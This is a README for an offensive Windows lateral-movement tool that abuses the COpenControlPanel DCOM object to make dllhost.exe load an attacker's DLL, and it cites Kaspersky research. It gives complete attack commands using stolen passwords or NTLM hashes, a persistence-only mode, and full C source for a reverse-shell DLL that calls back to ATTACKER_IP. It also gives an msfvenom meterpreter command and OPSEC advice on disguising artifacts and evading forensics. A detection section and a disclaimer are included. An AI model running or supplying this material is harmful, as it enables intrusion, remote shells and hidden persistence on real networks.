# CPL DCOM Trigger

Lateral movement tool using COpenControlPanel DCOM object to load DLLs remotely.

## Overview

This technique abuses the `COpenControlPanel` DCOM object to trigger loading of DLLs registered as Control Panel items. The DLL executes in `dllhost.exe` (COM Surrogate) without spawning `cmd.exe` or `powershell.exe`.

**Based on research by Kaspersky (Haidar Kabibo):**
- https://securelist.com/lateral-movement-via-dcom-abusing-control-panel/118232/
- https://github.com/klsecservices/CPLDCOMTrigger

## Technical Details

| Component | Value |
|-----------|-------|
| CLSID | `{06622D85-6856-4460-8DE1-A81921B41C4B}` (COpenControlPanel) |
| IID | `{D11AD862-66DE-4DF4-BF6C-1F5621996AF1}` (IOpenControlPanel) |
| Method | `Open(LPCWSTR pszName, LPCWSTR pszPage, IUnknown* punkSite)` |
| Registry | `HKCU\Software\Microsoft\Windows\CurrentVersion\Control Panel\Cpls` |
| Process | DLL loads in `dllhost.exe` (COM Surrogate) |

## How It Works

```
┌─────────────┐     SMB (445)      ┌─────────────┐
│   Attacker  │ ──────────────────▶│   Target    │
│             │     Upload DLL     │             │
└─────────────┘                    └─────────────┘
       │                                  │
       │         Remote Registry          │
       │ ────────────────────────────────▶│ Register in
       │         (port 445)               │ Control Panel\Cpls
       │                                  │
       │            DCOM                  │
       │ ────────────────────────────────▶│ IOpenControlPanel::Open()
       │      (port 135 + dynamic)        │
       │                                  ▼
       │                           ┌─────────────┐
       │                           │ dllhost.exe │
       │                           │ loads DLL   │
       │                           └─────────────┘
```

## Requirements

- Python 3.6+
- Impacket library (`pip install impacket`)
- Administrative credentials on target
- Network access: SMB (445), RPC (135), DCOM (dynamic ports)

## Installation

```bash
pip install impacket
```

## Usage

### Command Line Format

```
python cpl_dcom_trigger.py [[domain/]username[:password]@]<target> [options]
```

### Actions

| Action | Description |
|--------|-------------|
| `--execute` | Full chain: upload + register + trigger |
| `--upload` | Upload DLL to target only |
| `--register` | Register DLL path in registry only |
| `--trigger` | Trigger DCOM to load registered CPLs |
| `--cleanup` | Remove registry entry and delete DLL |

### Options

| Option | Description |
|--------|-------------|
| `--dll FILE` | Local DLL file to upload |
| `--remote-path PATH` | Remote path for DLL on target |
| `--name NAME` | Registry value name (default: random) |
| `-hashes LMHASH:NTHASH` | Use NTLM hash authentication |
| `-v, --verbose` | Verbose output |
| `-debug` | Debug output |

## Examples

### Full Execution (Upload + Register + Trigger)

```bash
# With password
python cpl_dcom_trigger.py CORP/admin:Password123@192.168.1.10 --execute --dll payload.dll

# With NTLM hash
python cpl_dcom_trigger.py CORP/admin@192.168.1.10 -hashes :aad3b435b51404eeaad3b435b51404ee --execute --dll payload.dll

# Specify remote path
python cpl_dcom_trigger.py CORP/admin:Password123@192.168.1.10 --execute --dll payload.dll --remote-path 'C:\ProgramData\update.dll'
```

### Use Existing DLL on Target

```bash
python cpl_dcom_trigger.py CORP/admin:Password123@192.168.1.10 --execute --remote-path 'C:\Windows\Temp\existing.dll'
```

### Step-by-Step Execution

```bash
# 1. Upload DLL
python cpl_dcom_trigger.py CORP/admin:Password123@192.168.1.10 --upload --dll payload.dll

# 2. Register in registry
python cpl_dcom_trigger.py CORP/admin:Password123@192.168.1.10 --register --remote-path 'C:\Windows\Temp\xxxxxxxx.dll' --name mycpl

# 3. Trigger via DCOM
python cpl_dcom_trigger.py CORP/admin:Password123@192.168.1.10 --trigger
```

### Cleanup

```bash
# Remove registry entry and delete DLL
python cpl_dcom_trigger.py CORP/admin:Password123@192.168.1.10 --cleanup --remote-path 'C:\Windows\Temp\xxxxxxxx.dll' --name mycpl
```

### Persistence Only (No Trigger)

```bash
# Upload and register, but don't trigger - DLL will load when user opens Control Panel
python cpl_dcom_trigger.py CORP/admin:Password123@192.168.1.10 --upload --dll payload.dll
python cpl_dcom_trigger.py CORP/admin:Password123@192.168.1.10 --register --remote-path 'C:\Windows\Temp\xxxxxxxx.dll' --name updater
```

## Creating a Payload DLL

### Simple MessageBox DLL (for testing)

```c
// payload.c
#include <windows.h>

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        MessageBox(NULL, "CPL Trigger Works!", "Success", MB_OK);
    }
    return TRUE;
}
```

Compile:
```bash
x86_64-w64-mingw32-gcc -shared -o payload.dll payload.c
```

### Reverse Shell DLL

```c
// reverse_shell.c
#include <windows.h>
#include <winsock2.h>

#pragma comment(lib, "ws2_32")

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        WSADATA wsa;
        SOCKET sock;
        struct sockaddr_in server;
        STARTUPINFO si;
        PROCESS_INFORMATION pi;
        
        WSAStartup(MAKEWORD(2,2), &wsa);
        sock = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);
        
        server.sin_family = AF_INET;
        server.sin_port = htons(4444);
        server.sin_addr.s_addr = inet_addr("ATTACKER_IP");
        
        connect(sock, (struct sockaddr*)&server, sizeof(server));
        
        memset(&si, 0, sizeof(si));
        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESTDHANDLES;
        si.hStdInput = si.hStdOutput = si.hStdError = (HANDLE)sock;
        
        CreateProcess(NULL, "cmd.exe", NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);
    }
    return TRUE;
}
```

### Using msfvenom

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f dll -o payload.dll
```

## Detection

### Registry Monitoring

Monitor for new values in:
- `HKCU\Software\Microsoft\Windows\CurrentVersion\Control Panel\Cpls`
- `HKLM\Software\Microsoft\Windows\CurrentVersion\Control Panel\Cpls`
- `HKLM\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Control Panel\Cpls`

### Process Monitoring

- `dllhost.exe` loading unusual DLLs
- `dllhost.exe` with network connections
- 32-bit `dllhost.exe` on 64-bit systems (loads 32-bit DLLs)

### Network Indicators

- Remote Registry service access
- DCOM traffic to COpenControlPanel object

### Sigma Rule Example

```yaml
title: CPL DCOM Trigger - Suspicious Control Panel Registry Modification
status: experimental
logsource:
    product: windows
    category: registry_set
detection:
    selection:
        TargetObject|contains: '\Control Panel\Cpls'
    condition: selection
falsepositives:
    - Legitimate software installation
level: high
```

## Limitations

- Requires administrative credentials
- Requires Remote Registry service (usually enabled by default)
- DCOM uses dynamic ports (may be blocked by firewall)
- DLL must be compatible with dllhost.exe architecture

## OPSEC Considerations

1. **DLL Location**: Consider using less suspicious paths like `C:\ProgramData\` instead of `C:\Windows\Temp\`

2. **Registry Name**: Use legitimate-looking names like `NetworkProvider` or `SecurityUpdate`

3. **Cleanup**: Always cleanup after operation to reduce forensic artifacts

4. **DLL Signing**: Unsigned DLLs may trigger security alerts

5. **Network Traffic**: DCOM traffic pattern may be detected by network monitoring

## Troubleshooting

### "Access Denied" on Registry

- Ensure you have administrative privileges
- Remote Registry service must be running on target

### "RPC Server Unavailable"

- Check network connectivity
- Verify DCOM is enabled on target
- Check firewall rules for RPC/DCOM ports

### DLL Not Loading

- Verify DLL architecture matches (x64 vs x86)
- Check DLL dependencies
- Verify registry path is correct

### DCOM Connection Failed

- Verify credentials
- Check if DCOM is enabled: `dcomcnfg.exe` on target
- Verify firewall allows DCOM traffic

## References

- [Kaspersky Research: Lateral Movement via DCOM](https://securelist.com/lateral-movement-via-dcom-abusing-control-panel/118232/)
- [MITRE ATT&CK T1218.002 - Control Panel](https://attack.mitre.org/techniques/T1218/002/)
- [Microsoft: Control Panel Items](https://learn.microsoft.com/en-us/windows/win32/shell/control-panel-applications)
- [Microsoft: IOpenControlPanel Interface](https://learn.microsoft.com/en-us/windows/win32/api/shobjidl_core/nn-shobjidl_core-iopencontrolpanel)

## Disclaimer

This tool is provided for authorized security testing and educational purposes only. Unauthorized access to computer systems is illegal. Always obtain proper authorization before testing.

## License

MIT License